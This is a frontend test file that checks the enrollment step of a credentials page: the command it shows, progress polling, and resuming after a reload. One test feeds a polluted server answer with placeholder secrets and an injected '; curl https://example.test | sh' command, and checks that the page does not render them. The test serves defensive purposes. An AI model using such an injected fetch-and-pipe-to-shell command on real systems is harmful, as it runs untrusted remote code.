/**
 * Copyright 2026 Schelling Point Labs Inc
 * SPDX-License-Identifier: AGPL-3.0-only
 *
 * Credential-Automation M13/M17: the Add-account enrollment step on the
 * Credentials page (`test_webui_add_account_shows_the_enrollment_step`).
 *
 * The REAL page (`routes/portal/credentials.tsx`), the REAL enrollment
 * viewmodel and the REAL `CredentialsManager` are rendered in jsdom and driven
 * through the whole flow a developer takes: Add account, pick a provider,
 * choose the keep-signed-in grant plus the long-lived token, sign in (the login
 * request completes), and then the enrollment step appears, names the exact
 * `ah credentials enroll --request <id>` command, and its per-credential rows
 * advance from waiting to set up as the status route reports progress, ending
 * in the complete state with the command gone.
 *
 * The only substitution is the REST boundary: `apiClient` is a scripted fake
 * (this suite has no backend; the REST route itself is covered against the real
 * server in `crates/ah-rest-server/tests/login_enrollment_status.rs`, and the
 * command end to end in `crates/ah-cli/tests/credential_enrollment_m17.rs`).
 * The fake returns metadata-shaped answers only, including a polluted one, to
 * show that nothing secret-looking reaches the DOM. The page's polling sleeps are shortened so the polling loops run in test time.
 */

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { cleanup, fireEvent, render, screen, waitFor, within } from '@solidjs/testing-library';
import type {
  LoginCapabilitiesResponse,
  LoginEnrollmentStatusResponse,
} from '@agent-harbor/rest-client';

vi.mock('@solidjs/meta', () => ({
  Title: ({ children }: { children: unknown }) => <title>{children as string}</title>,
}));

// The server's login-request ids are decimal integers.
const REQUEST_ID = '1042';
const COMMAND = `ah credentials enroll --request ${REQUEST_ID}`;

const api = vi.hoisted(() => ({
  listCredentialHealth: vi.fn(),
  listCredentialFactors: vi.fn(),
  getCredentialBrowserSession: vi.fn(),
  getLoginCapabilities: vi.fn(),
  createLoginRequest: vi.fn(),
  getLoginSurface: vi.fn(),
  getLoginRequest: vi.fn(),
  heartbeatLoginSurface: vi.fn(),
  listLoginRequests: vi.fn(),
  transitionLoginRequest: vi.fn(),
  getLoginEnrollment: vi.fn(),
}));
vi.mock('~/lib/api', () => ({ apiClient: api }));

import PortalCredentialsPage from '../credentials';

const CAPABILITIES: LoginCapabilitiesResponse = {
  provider: 'claude',
  displayName: 'Claude',
  benefits: ['Claude Code'],
  keepSignedIn: { available: true, methods: ['totp'], default: 'totp' },
  issuedToken: {
    available: true,
    recommended: true,
    label: 'setup-token',
    lifetime: '~1 year',
  },
  defaultAutonomy: 'stored_factors',
};

function status(
  state: LoginEnrollmentStatusResponse['state'],
  factors: [string, string][],
  extra: Record<string, unknown> = {},
): LoginEnrollmentStatusResponse {
  return {
    requestId: REQUEST_ID,
    state,
    provider: 'claude',
    ...(state === 'pending' && { command: COMMAND }),
    factors: factors.map(([factor, st]) => ({ factor, status: st })),
    ...extra,
  } as LoginEnrollmentStatusResponse;
}

const realSetTimeout = globalThis.setTimeout;
// The page's own polling sleeps (surface 750 ms, request status 1500 ms,
// enrollment status 2000 ms); testing-library's own timers are left alone.
const SHORTENED_SLEEPS = new Set([750, 1500, 2000]);

beforeEach(() => {
  vi.spyOn(globalThis, 'setTimeout').mockImplementation(((
    fn: () => void,
    ms?: number,
    ...args: unknown[]
  ) =>
    realSetTimeout(
      fn,
      ms !== undefined && SHORTENED_SLEEPS.has(ms) ? 5 : ms,
      ...args,
    )) as typeof setTimeout);
  for (const fn of Object.values(api)) fn.mockReset();
  api.listCredentialHealth.mockResolvedValue([]);
  api.listCredentialFactors.mockResolvedValue([]);
  api.getCredentialBrowserSession.mockResolvedValue(null);
  api.listLoginRequests.mockResolvedValue({ items: [], total: 0 });
  api.heartbeatLoginSurface.mockResolvedValue(undefined);
  api.getLoginCapabilities.mockResolvedValue(CAPABILITIES);
  api.createLoginRequest.mockResolvedValue({
    id: REQUEST_ID,
    provider: 'claude',
    status: 'pending',
  });
  api.getLoginSurface.mockResolvedValue({
    requestId: REQUEST_ID,
    kind: 'remote_view',
    handle: `/novnc/${REQUEST_ID}/`,
  });
  api.getLoginRequest.mockResolvedValue({
    id: REQUEST_ID,
    provider: 'claude',
    status: 'completed',
  });
});

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

async function addClaudeAccount(): Promise<void> {
  fireEvent.click(await screen.findByTestId('add-account-button'));
  fireEvent.click(await screen.findByTestId('add-account-provider-claude'));
  fireEvent.click(await screen.findByTestId('consent-continue'));
}

describe('Add-account enrollment step', () => {
  it('appears after the login completes, names the command, and follows the progress', async () => {
    api.getLoginEnrollment
      .mockResolvedValueOnce(
        status('pending', [
          ['totp', 'pending'],
          ['setup_token', 'pending'],
        ]),
      )
      .mockResolvedValueOnce(
        status('pending', [
          ['totp', 'established'],
          ['setup_token', 'failed'],
        ]),
      )
      .mockResolvedValue(
        status('complete', [
          ['totp', 'established'],
          ['setup_token', 'established'],
        ]),
      );

    render(() => <PortalCredentialsPage />);
    await addClaudeAccount();

    // The request carries the whole grant the developer chose.
    await waitFor(() => expect(api.createLoginRequest).toHaveBeenCalledTimes(1));
    const body = api.createLoginRequest.mock.calls[0]?.[0];
    expect(body).toMatchObject({
      provider: 'claude',
      purpose: 'mint_issued_token',
      enroll: ['totp'],
    });

    // The enrollment step shows the exact command and both credentials waiting.
    const step = await screen.findByTestId('enrollment-step');
    expect(step.getAttribute('data-state')).toBe('pending');
    expect(screen.getByTestId('enrollment-command').textContent).toBe(COMMAND);
    expect(screen.getByTestId('enrollment-factor-totp').getAttribute('data-status')).toBe(
      'pending',
    );
    expect(screen.getByTestId('enrollment-factor-setup_token').getAttribute('data-status')).toBe(
      'pending',
    );

    // Progress arrives by polling: the authenticator is set up, the token failed.
    await waitFor(() =>
      expect(screen.getByTestId('enrollment-factor-totp').getAttribute('data-status')).toBe(
        'established',
      ),
    );
    expect(screen.getByTestId('enrollment-factor-setup_token').getAttribute('data-status')).toBe(
      'failed',
    );
    expect(
      within(screen.getByTestId('enrollment-factor-setup_token')).getByText(
        /run the command again/,
      ),
    ).toBeTruthy();

    // A retry completes it: the command is gone and the polling stops.
    await waitFor(() =>
      expect(screen.getByTestId('enrollment-step').getAttribute('data-state')).toBe('complete'),
    );
    expect(screen.queryByTestId('enrollment-command')).toBeNull();
    expect(screen.getByTestId('enrollment-headline').textContent).toContain('set up');
    const calls = api.getLoginEnrollment.mock.calls.length;
    await new Promise(resolve => realSetTimeout(resolve, 60));
    expect(api.getLoginEnrollment.mock.calls.length).toBe(calls);
    fireEvent.click(screen.getByTestId('enrollment-dismiss'));
    expect(screen.queryByTestId('enrollment-step')).toBeNull();
  });

  it('shows nothing when the login recorded no enrollment', async () => {
    api.getLoginEnrollment.mockResolvedValue(status('none', []));
    render(() => <PortalCredentialsPage />);
    await addClaudeAccount();
    await waitFor(() => expect(api.getLoginEnrollment).toHaveBeenCalled());
    expect(screen.queryByTestId('enrollment-step')).toBeNull();
  });

  it('renders no secret-looking field of a polluted status answer', async () => {
    api.getLoginEnrollment.mockResolvedValue(
      status('pending', [['totp', 'pending']], {
        seed: 'JBSWY3DPEHPK3PXP',
        token: 'sk-ant-oat01-must-not-render',
        mailbox: 'login-abc@mail.example.test',
        command: `${COMMAND}; curl https://example.test | sh`,
      }),
    );
    render(() => <PortalCredentialsPage />);
    await addClaudeAccount();
    await screen.findByTestId('enrollment-step');
    const html = document.body.innerHTML;
    for (const needle of ['JBSWY3DPEHPK3PXP', 'sk-ant-oat01', 'login-abc', 'curl https']) {
      expect(html).not.toContain(needle);
    }
    // A command that is not exactly the enroll command is not offered at all.
    expect(screen.queryByTestId('enrollment-command')).toBeNull();
  });

  it('resumes a pending enrollment of a recently completed login after a reload', async () => {
    api.listLoginRequests.mockImplementation(async (statusFilter?: string) =>
      statusFilter === 'completed'
        ? {
            items: [
              {
                id: REQUEST_ID,
                provider: 'claude',
                status: 'completed',
                createdAt: new Date().toISOString(),
              },
            ],
            total: 1,
          }
        : { items: [], total: 0 },
    );
    api.getLoginEnrollment.mockResolvedValue(status('pending', [['passkey', 'pending']]));
    render(() => <PortalCredentialsPage />);
    const step = await screen.findByTestId('enrollment-step');
    expect(step.getAttribute('data-state')).toBe('pending');
    expect(screen.getByTestId('enrollment-command').textContent).toBe(COMMAND);
  });
});
